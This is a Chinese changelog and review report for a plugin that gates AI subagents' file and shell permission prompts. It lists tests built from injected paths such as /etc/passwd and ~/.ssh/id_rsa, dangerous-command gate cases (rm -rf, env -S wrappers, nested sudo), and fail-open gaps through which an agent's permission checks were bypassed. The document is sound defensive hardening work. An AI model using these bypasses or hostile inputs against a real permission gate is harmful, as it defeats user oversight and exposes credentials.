  ③ `lib/index.js` 里 `scanPathsLoose(` 只有 1 个调用点，且 `planGrantWrites(`、
  `sessionRules.add(`、`appendUserRule(`、`diskRule =` 四处实参都不许出现推测档；
  ④ 只有正文假路径、无结构化路径的畸形帧 ⇒ 自动分析**写不出任何**路径规则
  （`sessionRules.size === 0` 且 `toolGrantSize === 0`），但推测档照常预填那三个目录；
  ⑤ 决议**不带** `paths` 时，推测档每一项与「会话规则 ∪ 落盘规则」的序列化结果做
  `includes` 检查，交集为空。
- **推测档失败不得拖垮弹窗**：`inferredDirs(scanPathsLoose(toolCall), …)` 单独包了一层
  `try`（`lib/index.js` pending 事件处），文本扫描出任何岔子都只是少预填几行，
  `permission-pending` 事件与审批通道照常。
- **⚠️ 残留风险（用户已知并选择的形态）**：推测项既然被**预填**，用户**不改不删就点
  确认**时，这些目录仍会经 `paths` 通道落进规则。那条通道是**显式**授权（提交的是用户
  眼前文本框的内容），闸门只剩 `validateDeclaredPaths`（绝对路径、拒 `/`、非法丢弃、
  全非法视同空）与危险命令总闸。0.7.9 一侧不再为推测项做额外拦截——契约里已经没有
  「未勾选」这个概念，能做的只是把它们**排在后面**（用户一眼能看出后半截是猜的）。
  另外一条要说清的代价：两档拼成**同一个文本框**后，回传的 `paths` 数组里**没有来源标记**，
  所以落盘日志只能区分「用户给定 / 自动分析」，**无法**再区分「用户给定的这一行原本来自
  推测档」。要保留这条归因，需要宿主在提交时按档分开回传（属于契约变更，本轮未做）。
- **UI 侧（dispatch 宿主）需要配套改动才生效**：本仓库只负责把两组值放进载荷；
  「每行一个路径的可编辑文本框」的渲染在 `dsh-agent-dispatch` 那边，本轮未改
  （拼接顺序 `suggestedDirs → inferredDirs` 是宿主侧的实现约定，写在上面）。

### 老 `~/.dsh/.../allowlist.json` 在新语义下怎么被解释（只读兼容，未改写）

本轮**没有**读取、迁移、规范化用户磁盘上的那个文件（约束：不部署、不动 `~/.dsh`）。
下面说的是「新代码如何解释老条目」，用临时目录里的老形状文件验证
（`test/permission-rules.test.js` 的「老 allowlist.json 只读兼容」一节）。

- 目录子树语义与老写法**完全兼容**，`*` 不会被读成字面目录名：
  `/tmp/*`、`/tmp/**`、`/tmp/`、`/tmp` 四种写法都命中 `/tmp/build/out.txt`
  （`compileRulePath` 认「分隔符后紧跟 `*`/`**`」或「尾斜杠」为**显式目录**写法，
  并把 `/*` 剥掉后再做真身解析；macOS 上 `/tmp` 解析到 `/private/tmp`，请求侧走
  同一套解析，所以两边一致命中）。
- 需要**改写**的只有一种写法：`/tmp*`（`*` 前面没有分隔符）——它不是目录写法，而是
  一个名叫 `tmp*` 的字面目录（且因为 basename 不带点扩展名，启发式仍把它当目录），
  于是**永远命中不了** `/tmp/x`。推荐等价写法：直接写 `/tmp`（想要「仅这一层」的
  语义时写 `/tmp/` 也一样，两者都是子树）。
- 老条目缺 `product` 字段 ⇒ 只有当规则里的 `tools` 带 `product:` 前缀时才需要 product；
  纯路径规则不受影响（`compileRuleTools` 只在裸名时才要求规则自带 product）。
- 老条目指向「basename 带扩展名且磁盘上不存在」的路径（例如 `~/.dsh` 写成
  `/Users/x/.dsh` 时该目录尚未创建）会被启发式判成**文件**，只命中自身、不命中子树。
  这是既有启发式的已知边界（`compileRulePath`：显式写法 > 磁盘真相 > 字面扩展名），
  不是本轮引入的回归；想稳定表达目录意图就写 `/Users/x/.dsh/` 或 `/Users/x/.dsh/*`。
- 读侧**只读**：`readUserAllowlist` 不改文件字节（用例断言读一次、读两次之后
  文件内容与读之前完全相同）；写侧 `appendUserRule` 追加新条目时老条目原样保留、
  不重排、不补 `tools` 字段。

### 已知限制（仍未解决）

- 其他产品若同样不给 `name`/`toolName`/`_meta`，或只给一个不在 `TOOL_NAME_SLUGS`
  里的名字（本分支按用户口径**套了白名单**，比 `name`/`toolName` 侧更严），仍会退回
  L2 逐路径 / L3 仅本次。抓手自本版起变好：缺口C 的结构化日志会无条件打出
  `_meta` 里的工具名与命名空间键名。
- 白名单套在 `_meta` 侧的代价已写入 `resolveToolName` 头注释：将来某产品的真工具名
  （如 `search_codebase`）需要按名记忆时，只能往 `TOOL_NAME_SLUGS` 追加。
- 缺口A 的 `paths` 覆盖只作用于**授权写入**这一步；请求侧的路径识别仍由缺口D 的
  `extractPaths` 决定。用户给定目录里若有符号链接出界，`coverage` 走真身解析，
  与既有规则同源，本层不额外收紧。
- 跨产品隔离、`permId` FIFO 缺省逻辑本版未触碰；`lib/user-allowlist.js` 本版只改了
  「读侧允许 `tools`-only 规则」与新增 `tools` 档写入维度两处（见缺口A 的 ⚠️ 条目），
  进程级隔离（`rule.cwd` 全等 + paths 子集）语义未变。
- **冻结包不含依赖（第五轮终审 Minor-2，只登记）**：交付用的冻结包
  （`/tmp/dsh-plugin-product-subagents-0.7.9-freeze.tar.gz`）**不含 `node_modules`** ——
  直接解包跑 `node --test` 会得到 **195/16**（缺 `@agentclientprotocol/sdk` / `zod` 等依赖），
  软链或复用仓库 `node_modules` 后才是全绿。**冒烟测试必须复用仓库的 `node_modules`**
  （`ln -s <repo>/node_modules <unpacked>/node_modules` 或直接在仓库内跑）。
- **`bash deploy.sh` 是已知分歧里最可能咬人的一条（第五轮终审 Minor-3，只登记）**：
  本仓与宿主共 5 处分歧（见上方 Major-2 的清单），其中 `bash deploy.sh`（裸解释器执行脚本）
  **本仓判 `null`（放行）**、宿主按 `SHELL_STDIN_RULE='shell-stdin'` **保守转交互**。
  它是日常最常出现的写法（`bash deploy.sh`/`bash build.sh` 之类），**保留现状不改行为**
  （本仓只认命令正文里能自证的 `rm -rf` 之类；脚本内容不在载荷里，看不到），但使用本插件时
  要按"这条不会被危险门拦下"来预期。

### Tests

`npm test`（= `node --test`）：**463 项全绿，0 失败**（0.7.8 交付时基线 352 项，
0.7.9 净增 111 项——其中前两轮复审修复追加 20 项、第三轮复审修复追加 19 项，
未删除任何既有用例）；`node scripts/lint.js`
（对 `lib` + `test` 逐文件 `node --check`）：**lint ok: 56 files**（0.7.8 为 54；
本版新增 1 个测试文件 + 1 个 lib 模块 `lib/execute-frame.js`）。

- **第三轮复审追加 19 项**：`test/dangerous-commands.test.js` 的
  「第三轮复审 B-1」整组 9 项（门与 `kind` 解耦的现场帧、`arguments.command` 两种
  形状、`kind` 缺失/空白/数字、`kind` 缺失 + `title` 为命令正文、纯 Edit 帧阴性对照、
  阳性对照，以及**同一帧在路径侧仍为空集**的不对称断言；两条既有断言被就地改成阳性
  并写明理由）**+「追加裁定：名单与宿主侧对齐」整组 6 项**（5 条名单含 `yarn npm publish`、
  取值选项跳过、**大小写归一**（`pnpm -C /tmp publish` 必须命中这条专门钉坑）、
  透明包装、解一层 shell（含粘连 `-c'…'`、2 层上限 `shell-nesting`、`-C` 不算 `-c`）、
  误伤守卫回归；第 3 条既有断言（"已知不覆盖"整组）被拆成"已覆盖/仍不覆盖"两组）；
  `test/extract-paths.test.js` 的「第三轮复审 Major-1」整组 4 项
  （F 组四条原文载荷、`content[].content.text` 值为对象、八个数据键的"换名就漏"形状、
  结构性来源一条不许砍、纯数组嵌套不再绕过深度护栏）；`test/permission-handler-wiring.test.js`
  的端到端 1 项（`kind:'other'` 的 bash 帧带真命令字段 ⇒ 已授权 `qoder:bash`
  也必须再弹一次，不得静默 `allow`）。

- **缺口D 修正追加 11 项**：`test/permission-handler-wiring.test.js` +6（Edit 帧两档
  分离 + 预填顺序为「结构化在前、推测在后」、只有正文假路径的畸形帧自动分析写不出规则、
  用户删行后显式回传 `paths` 才写且只写剩下的行、execute 帧命令路径归
  `suggestedDirs` 且推测档排除、决议不带 `paths` 时推测档 ∩ 写入面为空、源码不变量）；
  `test/permission-rules.test.js` +5（`inferredDirs` 的规范化口径与 `suggestedDirs`
  一致、重合项排除、`structuredDirs` 缺省/畸形不抛、`rawInferred` 畸形不抛、
  `planGrantWrites` 的 legacy 出口仍原样引用自动分析那一份）。

- **新增 `test/toolcall-log-summary.test.js`（14 项，缺口C）**：结构化摘要的字段齐备性、
  单行性、预览限长（含 200/自定义 40 两个边界与 `…[+N字符]` 标注）、`_meta` 工具名、
  多 diff 块、`locations`/`arguments`、原型链字段不算产品写的信息、非对象载荷不抛，
  以及两条**差分**用例（同一份载荷下旧写法丢哪些字段、新写法一个不丢）+ 一条
  源码不变量（调用点不许退回 `slice(0,500)`，且只有一处调用点）。
- **`test/permission-handler-wiring.test.js`（+3 个 describe、18 项，缺口A/B 接线面）**：
  给定目录恰好入规则、不存在目录不放大到父目录、已存在目录保留自身、
  `paths`/`tools` 互斥两个方向、`[]` ⇒ 只写工具档并免弹、`[]` + 无工具名 ⇒ 什么都没写、
  非法条目逐条丢弃（含计数与原因）、全非法 ⇒ 等价 `[]`、`paths` 缺省的 legacy 回归守卫、
  旁挂表按 permId 隔离且消费即删、工具档命中后危险命令三条例外仍逐次询问；
  `allow-always` 三条落盘用例（`paths` 档、`tools` 档、失败归因）一律用注入的
  `appendUserRule` 捕获 + `mkdtempSync` 临时目录读回，**不碰用户真实 `~/.dsh`**；
  缺口B 三条（`suggestedDirs` 取父/去重/规范化、老字段齐备、畸形 `paths` 不抛）。
- **`test/permission-rules.test.js`（+4 个 describe、24 项）**：`validateDeclaredPaths`
  逐条校验与丢弃原因、`planGrantWrites` 三条出口与互斥不变式、`suggestedDirs` 纯逻辑
  （注入假 fs，不依赖磁盘）、老 `allowlist.json` 只读兼容（读前读后字节全等、
  `/tmp/*` 与 `/tmp` 等价、`/tmp*` 命中不了、`tools`-only 新条目与老条目共存）。
- **`test/extract-paths.test.js`（+4 项，缺口D）**：非执行类帧夹带 `command` 不扫、
  `kind` 明确非执行类一票否决、Edit 帧路径集合**恰好**等于 `content[]` 各 diff 块的
  `path`（多块/去重/保序 + `rawInput.file_path`/`rawInput.path` 两级回退）、
  `newText` 塞满假路径的差分流（旧兜底确实会抓进 `/etc/passwd`、
  `Library/Preferences` 这类正文路径），兜底只在执行类命令正文这一场合合法。
- **改动的既有断言（4 处，全部因缺口D 的收口，逐条在测试里就地写了理由）**：
  `test/extract-paths.test.js` 里多行值 `/tmp/a\r\nb`、散文句
  `target: 'the file at /tmp/x.txt is missing'`、200 层嵌套对象这三条原本期望扫出路径，
  现改为期望空集（它们都不是执行类命令正文，正是本轮要关掉的面）；
  「兜底仍在」那条改为断言 `extractStructuredPaths` 为空 + `extractPaths` 走执行类兜底。
  `test/allowlist.test.js`「extractPaths: 嵌套 arguments 与 content 文本」的期望值未改，
  而是把 `arguments.command` 与 `name`/`title` 的执行类判定补进实现来保持兼容
  （见缺口D 的 ⚠️ 上报条目）。
- **复审修复追加 20 项**（B-1/M-1/M-2/M-3）：
  `test/extract-paths.test.js` +6（B-1：验收用例「编辑 `a.json`、正文含
  `{"path":"/etc/passwd"}` 与 `{"dest":"~/.ssh"}` ⇒ 只返回 `/p/a.json`」、正文键逐个剪枝、
  旧下钻分支与旧文本扫描的**差分证明**、容器键 `arguments` 下钻保留、非容器键不下钻、
  `content[].content.text` 多层剪枝）；
  `test/dangerous-commands.test.js` +7（M-1：`arguments.command` 的 JSON 字符串与对象两种
  形状、`kind=execute` 形态、来源优先级不变、畸形 `arguments` 不抛不命中；M-2：`kind` 明确
  非执行类一票否决**且与 `extractPaths` 同口径**、`kind` 缺失时按 `name`/`title` 兜底）；
  `test/permission-state.test.js` +3（M-3：cwd 绑定的会话规则不跨 cwd 生效、`cwd=null`
  通配形状对照 + 工具名档 cwd 全等、同 cwd 幂等去重）；
  `test/permission-handler-wiring.test.js` +4（B-1 端到端：编辑 JSON 配置后**没有**任何
  `~/.ssh*` 进会话规则、随后对 `~/.ssh/known_hosts` 的请求仍须弹窗；allow-always 的**落盘**
  出口同样干净（会话/落盘两条出口都验）；前置差分；旧行为对照证明本组断言有牙齿）。

- **第四轮复审修复追加 21 项**（阻断 / Major-1 / Major-4 / Minor）：
  `test/extract-paths.test.js` +7（新增 describe「第四轮终审阻断」：修法①「带 `type` 的正文
  对象不得被当块下钻 ⇒ 改回 `hasOwnProperty('type')` 即转红」、修法① 同一份谓词（`files[]`
  分支 + 内层真块仍取的反向断言）、修法② 只认 toolCall 顶层（`arguments.content`/
  `rawInput.locations` 一律当正文 + 顶层 `content[]` 不许砍）、修法③ `_meta` 出白名单、
  Minor-2 `locations` 块形状统一、Minor-3 throwing getter 不抛、**差分证明**旧判定确实
  会把那几条正文路径收进产物）；
  `test/dangerous-commands.test.js` +8（Major-1 三条：四种 `-S`/`--split-string` 写法命中、
  多 token payload 里其它规则同样生效、`env -S "ls /x"`/`echo …`/空取值不过度命中；
  Minor-1 两条：跳数预算边界（8 跳判规则、第 9 跳起 `wrapper-nesting`）与无害命令不误报；
  Major-4 三条：`title:'bash'` + `content[].content.text` 命中、补回
  `{title:'execute', rawInput:{command}}`、阴性对照；另 +1 条跨仓边界差异逐条钉住
  （`coreutils` / `find -exec` / shell-stdin / `bash -C`）与 `valueOptionsOf` 防御断言）；
  `test/permission-handler-wiring.test.js` +5（Major-1 **监听器层**端到端：已授权
  `qoder:bash` 时 `env -S`/`--split-string`/`sudo×9` 各新增一次 `pending` + 安全命令阴性
  对照；阻断端到端 4 条：前置提取只含真目标、`allow-session` 后会话规则无 `~/.ssh*` 且
  随后读 `known_hosts` **仍弹窗**、`allow-always` 落盘（真实 `appendUserRule` +
  `readUserAllowlist` 写临时目录读回）同样干净、**对照组**证明断言有牙齿）。
- **本轮无既有断言被放宽或删除**：只**新增**断言，并把上一轮删掉的那条正向断言补回
  （见 Major-4）；`node --test test/*.test.js` ⇒ `# tests 484 / # pass 484 / # fail 0`。

#### 读数订正（第五轮冻结时刻）

上面这条 `484` 是**第四轮冻结时刻**的读数，保留为历史记录。第五轮修复后全量读数为
`node --test test/*.test.js` ⇒ **`# tests 494 / # suites 71 / # pass 494 / # fail 0 /
# cancelled 0 / # skipped 0 / # todo 0`**，`node scripts/lint.js` ⇒ **`lint ok: 56 files`**。
第五轮净增 **10 项**（`test/extract-paths.test.js` 新增 1 个 describe / 6 项：23 键 × 2 形状全量、
加 `type` 的既载荷、Minor-4 的 X1、`locations[].content` 同族、Major-1 的块级 `path` 类型闸、
真帧零回归一组；`test/permission-handler-wiring.test.js` 新增 1 个 describe / 4 项：前置 23 键 +
B5 阴性对照、会话档端到端、落盘档端到端（真实 `appendUserRule`/`readUserAllowlist` 写临时目录 +
真实读盘参与后续判定）、对照组）；**未删除、未放宽、未加 `skip`/`only` 任何既有断言**，
唯一一条被**更正**的既有断言（`test/extract-paths.test.js:410-411`）已在
上方「被更正的既有断言」逐条报备。

### 版本

`package.json` 版本 `0.7.9`。本轮**不部署**：不改 `~/.dsh`、不安装到运行时目录，
线上生效的仍是 0.7.8。

## [0.7.8] — 2026-10-05

用户需求：「会话内允许」此前按**路径**记忆，换个路径又弹窗；改为按**工具名**记忆——
在某主代理会话内允许过某工具后，同一主代理会话内所有子代理的相同工具调用直接放行，
直到进程结束。宿主不可改，故 ACP/product 侧全部在本插件内实现。

### Changed

- **L1: 工具名解析 `resolveToolName(toolCall)`（`lib/permission-state.js`）**——按
  `toolCall.name` → `toolCall.toolName` → `toolCall.title` 顺序解析可授权的工具名，
  命中即以 `product:toolName` 写入会话级工具名授权（`sessionRules.addToolGrant`），
  预检在 `lib/index.js:295` 于弹窗前放行，跨路径、跨子代理生效。
  - `name`/`toolName` 侧**非占位、且不在权限范围拒绝集内即收**（过滤
    `UNINFORMATIVE_CATEGORY` 与 `PERMISSION_SCOPE_SLUGS`，后者见下方 G-1 条）；
    `title` 侧**必须命中 `TOOL_NAME_SLUGS` 白名单**才被当作工具名。
    解析结果自本版起为 `{ value, source }`，`source` 随 `permission-pending`
    载荷下发（见 Fixed 的 m-1 条），不再由调用侧反推。
  - **这个不对称是有意的，不是遗漏**：ACP 协议里 `name`/`toolName` 本身就是工具名
    （取值空间是工具表，各产品自带、白名单列不全），而 opencode 链路的 `title` 被当作
    **权限类别 slug** 使用（同 `lib/bridges/acp.js:78-90` 的 `KIND_LABEL` 分表处理），
    里面既有 `bash`/`edit` 这种恰好指代单个工具的，也有 `external_directory`
    （工作区外读+写这一**权限范围**）、`doom_loop`（循环保护这一**保护机制**）这种
    指代不了单一工具的。title 是唯一会把「权限范围」伪装成「工具名」的入口，
    所以只有它需要白名单。理由已写入 `resolveToolName` 的函数头注释，
    以免后来人"顺手统一"两个方向中的任意一个。
- **L2: 解析不出工具名但解析得出路径 → 只写路径级会话记忆**（`lib/index.js:395`
  `const effectiveCategoryKey = toolName ? categoryKey : null`）：类别规则在 `toolName`
  为 null 时语义过宽（记住 `external_directory` 等于此后所有无路径的该类请求都放行），
  故 L2 不写类别规则、也不写工具名授权，只写一条路径规则，**沿用既有 `cover()`
  前缀语义**。
  - **L2 的粒度是「父目录级」，不是「单个文件级」**：写入时经
    `expandPathsWithParents`（`lib/allowlist.js:126-141`）补上直接父目录，因此授权
    `/tmp/a.txt` 实际同时记住了 `/tmp`，此后 `/tmp/<任意文件>` 都不再弹窗。这与用户
    裁决的"解析不出工具名就解析**目录地址**"一致。**该语义是 0.6.2 起的既有行为，
    本版没有改它**——只是 L2 首次把它当作唯一的记忆通道（0.7.7 及以前所有请求都同时
    有路径规则和工具名授权两条通道，看不出这条通道的粒度边界）。
    已知后果，按目录级理解即可：一条工作区外文件路径被"会话内允许"后，
    **同目录其它文件在同一主代理会话内不再弹窗**；跨目录仍弹。
- **行为反转（用户已裁决接受）**：v0.6.2(m5)「执行类一律不进会话期记忆」在
  **工具名维度**上被反转——`bash`/`shell`/`exec` 等执行类 slug 已收录进
  `TOOL_NAME_SLUGS`，可按工具名记忆。`isExecutionCategory` 对**路径/类别规则**
  的拒写不变（无路径的执行类请求仍不落类别规则）。

### Security Fixed（行为收紧）

- **L3: 工具名与路径都解析不出 → 本次放行一次，但不写入任何会话级授权**
  （`lib/index.js:434-441`：`btnOutcome='allowed-once'`（`:435`）+ warn「本次未写入任何授权」
  （`:441`））。
  **这是相对 0.7.7 的行为收紧**：0.7.7 无脑取 `name || toolName || title` 作工具名，
  opencode 的 `title='external_directory'` 会被写成一条工具名授权，而工具名授权预检
  （`lib/index.js:295`）**完全不看路径**，于是同会话内此后**任意工作区外路径**的读写
  请求都被静默放行（实测：`/outside/ANYWHERE/x.txt`、`/Users/me/.ssh/id_rsa` 均命中放行）。
  0.7.8 下该 slug 不再具备工具粒度，落入 L2/L3。
  另注：L2 分支（`reqPaths` 非空却写不出规则，正常不应到达）此前误标为 L3，
  本版已把该处注释正名为「L2 路径写入失败」（`lib/index.js:421-424`，纯注释、
  未动判据/返回值/日志/断言）。
- **G-1（终审端到端实测复现后补修，安全相关）：权限范围 slug 在 `name`/`toolName`
  侧同样无条件拒绝**。0.7.8 初版的白名单只加在 `title` 侧（那处不对称是刻意的，见
  Changed 的 L1 条），于是 `{name:'other', toolName:'external_directory'}` 这类载荷
  仍会解析出 `toolName="external_directory"`（`source="name/toolName"`），点「会话内
  允许」后写出一条**会话级工具名授权**，而工具名授权预检完全不看路径 → 第二次同类
  请求静默放行。这等价于把 0.7.7 的「任意工作区外路径放行」缺口换个入口搬回
  `name`/`toolName` 侧，直接违背用户口径「**什么都分析不出来时，不要授权任意工作区外
  路径权限**」。它不是本版新引入（`{toolName:'external_directory'}` 单独出现时
  0.7.7 与 0.7.8 初版都已如此），但本版 m-2 拓宽了同一规则的覆盖形状。
  **修法**：新增显式拒绝集 `PERMISSION_SCOPE_SLUGS`（`lib/permission-state.js:387`，
  存"去分隔符、去大小写"形态；归一化函数 `permissionScopeKey:394-401`、判定
  `isPermissionScopeSlug:403-405`），内容 `external_directory`、`doom_loop`，
  **在 `resolveToolName` 的三个来源上无条件应用**——`name`/`toolName` 侧 `:505`、
  `title` 侧 `:512`。方向是**只收紧不放宽**：该集合只会让更多载荷返回 null → 落 L2/L3。
  它与白名单的分工是「**白名单防漏、黑名单防误**」，两者不冲突：白名单必然列不全，
  所以 `name`/`toolName` 侧不套白名单；但已知的、专门描述"权限范围/保护机制"的 slug
  在任何来源下都不是工具名。**误伤核对**：`TOOL_NAME_SLUGS` 全部 15 个成员以及
  `Write` 这类真名，在 `name`/`toolName`/`title` 三侧均仍可解析（用例逐成员覆盖）。
  理由已写入 `TOOL_NAME_SLUGS` 与 `resolveToolName` 的注释块。

### Fixed

- **授权键含 product 前缀**：`grantKey = `${productSlug}:${normalized}``
  （`lib/permission-state.js` `addToolGrant:230` / `toolGrantCovers:257`），
  同主代理会话下 A 产品的授权不放行 B 产品的同名工具。
- **`UNINFORMATIVE_CATEGORY` 写入侧（`lib/permission-state.js:229`）与命中侧（`:256`）
  同时过滤**，占位值不再产生通配授权。
- **把「按真实写入返回值组织日志」这一既有结构延伸到 L2/L3 并细化文案**：
  「`addToolGrant` 返回值参与日志组织」这件事 **0.7.7 就有**（`toolGranted` 直接吃返回值，
  0.7.7 `lib/index.js:383` 起即是 `stored.ok` / `toolGranted` / 仅本次 的三分支，
  见该版 `:388-394`），本版**不是新发明这个结构**。本轮做的是：
  ① 把该结构覆盖到新引入的 L2/L3 分支（`lib/index.js:420-441`）；
  ② L1 命中时把解析来源一起打进日志（`toolName(source)`）；
  ③ L2/L3 的失败原因改用条件式（`grantFailNote` `:429-431` / `l3Cause` `:438-440`），
  使「未能解析出工具名」这类话只在为真时说（详见下面 M-2 条）。
  首/次分支的判据、返回值与既有断言均未改动。
- **M-2（本版新引入缺陷，已修）：重复点击不再把「已授权」说成「什么都没写」**。
  `addToolGrant` 的布尔只回答「本次有没有写进一条**新**条目」，重复点击时返回 `false`
  而授权其实早已生效（`lib/permission-state.js:237` 把「已存在」与「被拒」并成一个
  `false`）。qoder 会把同一 `requestPermission` 连发多条（实测间隔 134–600 ms），
  用户对每条各点一次即触发：第二次点击落入 L3 分支，打出「未能解析出工具名」
  「本次未写入任何授权」两句**与事实相反**的话，并把 `btnOutcome` 从 `granted-session`
  降为 `allowed-once`（消费方看到的本轮结果失真）。
  修法为**写入前预检**（未改 `addToolGrant` 契约）：`lib/index.js:403-409` 与
  `:448-452` 先取 `grantPreexisting = toolGrantCovers(...)`，再取
  `grantWritten = addToolGrant(...)`，合并出 `toolGranted = grantWritten || grantPreexisting`，
  并仅在非首次写入时追加「（该会话此前已存在同名工具授权，本次未重复写入）」说明。
  首次授权路径的文案与改动前**逐字节一致**（插空串）。
  *未采用三态返回值方案的原因*：`test/permission-state.test.js:344`
  以 `assert.equal(rules.addToolGrant(...), false, '重复写入返回 false')` 钉死了布尔契约，
  改三态必然要动既有断言——本轮禁止动断言，故选预检方案。
- **M-2 同类项（终审裁定补修，纯文案）：allow-always 失败日志的归因不再一刀切**。
  `lib/index.js:465-471` 的 `noGrantReason` 原为 `(toolName ? 'addToolGrant 返回 false'
  : '未能解析出工具名…')` 两分支：当 `toolName` 非空但 `bindParentSessionId` 为 null 时，
  `addToolGrant` **根本没被调用**（被 `:450-451` 的三元短路），旧文案却宣称"返回 false"，
  把「无写入目标」说成「写入被拒」。现按真实原因三分：①解析不出工具名 /
  ②`无会话级写入目标（缺少主代理会话 id，本次未调用 addToolGrant）` /
  ③`addToolGrant 调用后被拒（product 非字符串/空，或工具名归一化后为空/占位）`。
  **只改字符串**：`!toolGranted`、`!toolName`、`!bindParentSessionId` 三个判据、外层
  `''` 兜底、`btnOutcome`、`:472` 的 `console.error` 模板均逐字未动。
  核对结论：无任何既有断言匹配旧串 `addToolGrant 返回 false`（全库检索 0 命中）；
  `:587`/`:595` 统计 `缺少主代理会话 id` 的两条断言只走 allow-session，`noGrantReason`
  在该路径不可达；`:615`/`:634` 只禁「已写入」，新串不含该子串。
  ③ 之所以近似不可达：条目已存在（去重）由 `:448` 的 `grantPreexisting` 兜住，
  不会落到 `!toolGranted`，故 ③ 只剩 `addToolGrant` 自身入参校验不合法一种可能。
- **m-1：`toolNameSource` 由 `resolveToolName` 自己给出，不再由调用侧反推**。
  原反推式 `toolCall?.name || toolCall?.toolName ? 'name/toolName' : 'title'`
  在「`name` 是占位值、真正命中的是 `title`」时说谎：`{name:'other',title:'bash'}`
  会被标成 `name/toolName`，而实际走的是白名单 title 通道。现
  `resolveToolName` 返回 `{ value, source }`（`lib/permission-state.js:493-517`，
  `TOOL_NAME_SOURCE` `:481-484`），`lib/index.js:190-192` 直取，
  `permission-pending` 载荷的 `toolNameSource` 与日志同源。仅修标注，不影响是否授权。
- **m-2（改进）：`name` 被占位过滤后继续看 `toolName`**。0.7.8 初版写作
  `const nameRaw = tool.name || tool.toolName`，当 `name` 是占位值（`other`/`unknown`/
  空白）而 `toolName` 带真名时，`||` 已把两者吞成一个、真名随占位过滤一起丢弃。
  现改为对 `[tool.name, tool.toolName]` 逐个试（`lib/permission-state.js:499-507`），
  占位过滤强度不变（`{name:'other',toolName:'Write'}` → `Write`）。
  这是**解析覆盖面的改进**，不是回退修复：0.7.7 及以前同样取不到该真名。
- **m-6：`sessionRules.add()` 无可写路径时补上 `reason`**。
  `lib/permission-state.js:202` 的兜底分支原先只回 `{ok:false}` 不带 `reason`，
  调用侧 L2 日志只能打成「路径/类别记忆也失败（未知）」，把「相对路径被 expand 滤光」
  这类可归因的失败说成不可知。现返回 `reason: 'no-usable-paths'`。
  `:180` 的 `!parentSessionId` 早退未动（保持 `cover/add` 入参不变量）。

### 已知限制（本版未解决，非缺陷）

- **opencode 真实 `requestPermission` 载荷始终未采集到**（M-1）。本版关于
  "`title` 装的是权限类别 slug 而不是工具名"的判断，**依据是显示侧的既成事实**——
  `lib/bridges/acp.js:78-86` 的 `describe()` 用 `KIND_LABEL` 表按 `tool.title` 查
  人类可读标签（`edit`/`bash`/`webfetch`/`doom_loop`/`external_directory` 五个键），
  即本插件早在 0.4.x 就按"title 是类别"来渲染弹窗。**没有一份 opencode 原始载荷
  被留存或抓取过**，因此 `name`/`toolName`/`kind` 在 opencode 链路里到底填不填、
  填什么，属于未知。测试里所有 `toolCall` 均为手工构造。
- **该未知的安全后果已核对，方向是 fail-closed**：白名单未命中的 `title` **一律落
  L2/L3**（`lib/permission-state.js:508-516`：白名单不中即 `return null`），
  最多是"该记的没记住、下次仍弹窗"，不会多放行任何东西；`name`/`toolName` 侧不设
  白名单，但 G-1 的 `PERMISSION_SCOPE_SLUGS` 已在该侧堵掉已知的两个权限范围 slug，
  真工具名照旧命中（m-2 后覆盖面更宽）。
  与 `KIND_LABEL` 的交叉核对结论：5 个键 ∩ `TOOL_NAME_SLUGS` =
  `edit` / `bash` / `webfetch` 三个 → 走 L1（它们确实各自指代一个工具，是想要的行为）；
  `doom_loop` / `external_directory` 两个 → 走 L2/L3（正是 0.7.8 要拦的"权限范围/保护机制"）。
  **当前没有任何真实类别 slug 被这个白名单误伤。**
- **残留风险面（三条，其中第 ③ 条是 fail-open 方向，不要当成"已彻底解决"）**：
  - ① opencode 日后新增一个恰好指代单个工具、但没进 `TOOL_NAME_SLUGS` 的类别 slug →
    该工具退化为路径级记忆，**多弹窗**（fail-closed）。
  - ② qoder / deveco 若把工具名写进 `title` 且该名不在白名单 → 同样退化为路径级，
    **多弹窗**（fail-closed）。①② 的处置动作都是"往白名单加一个 slug"，纯追加。
  - ③ **`PERMISSION_SCOPE_SLUGS` 同样是显式列举的清单，本身也可能不全**：若将来某产品
    把**新的**权限范围/保护机制 slug（如 `filesystem_write`、`network_access`、
    `yolo_mode` 之类）塞进 `name`/`toolName`，它仍会被当作工具名授权并跨路径免弹——
    **这一条的方向是"少弹窗"，即 fail-open，性质与 0.7.7 那个缺口同类**，故如实记录、
    不写作"已彻底解决"。同理，缩写/改名不在归一化射程内（`permissionScopeKey` 只处理
    大小写与分隔符，`externalDir` 不会命中；我们**故意没有**把它测成契约，以免把绕过
    固化成承诺）。处置手段只有两条：往拒绝集追加该 slug，或给该产品改配白名单。
  - **真机复核抓手**：`lib/bridges/acp.js:480` 会把原始载荷打到 stderr——
    `[product-subagents:perm] <command> requestPermission toolCall=<JSON 前 500 字符> options=…`。
    接上真机后按该日志一次性确认各产品 `title`/`name`/`toolName` 的实际取值空间，
    再决定两张清单要不要扩。**这一步是本版遗留的最重要待办。**
- **会话级工具名授权没有撤销入口**（m-8）。唯一清理点是 `session/disposed`
  （`lib/index.js:142-149` → `sessionRules.dispose`）；用户此后即使改点「拒绝」，
  也**不能**反向覆盖已经生效的工具名授权——预检在 `lib/index.js:295` 就 `return 'allow'`
  并结束本次，位于本轮拒绝判定 `isRoundRejected`（`:307`）**之前**，deny 分支根本走不到。
  这个先后次序 **0.7.7 完全相同**（0.7.7 亦为"先预检放行、后查本轮拒绝"），
  故**不是本版引入的回归**，只是本版把工具名通道变成主记忆维度后，其影响面从
  "同路径"扩大到"同会话内该工具名所有路径"。要立刻收口只有：退出宿主进程，
  或让主代理会话结束（`session/disposed`）。落盘的「总是允许(项目)」另有
  `allowlist.json`，可由用户手动编辑删除。
- **L1 免弹作用域 = 主代理会话 × product**，不区分子代理、不区分路径、不落盘；
  与 `sessionRules.cover` 的路径通道同级、互不覆盖（任一命中即放行）。

### Tests

- 新增 `describe('v0.7.8 L1/L2/L3 三级降级')`，现 **11 条**用例
  （`test/permission-handler-wiring.test.js:684-1126`）。其中**初版 6 条里有 4 条**
  （L2 / L3 / 跨产品 / 回归反证）在本版收尾前处于 **`cancelledByParent`**
  状态、从未真正执行：
  L2 用例给 `createSessionRules` 注入了 identity `expand`，
  而它断言的「同目录兄弟路径命中」恰恰依赖生产 `expandPathsWithParents` 的补父目录语义，
  于是第二次请求落在弹窗分支而用例没有应答者，`await` 永不 settle → 事件循环耗尽 →
  整个 describe 中止。**属测试写法缺陷**（判定证据：identity expand 下
  `cover(兄弟路径)=false`，生产 expand 下 `=true`，完全不同路径两者都为 `false`），
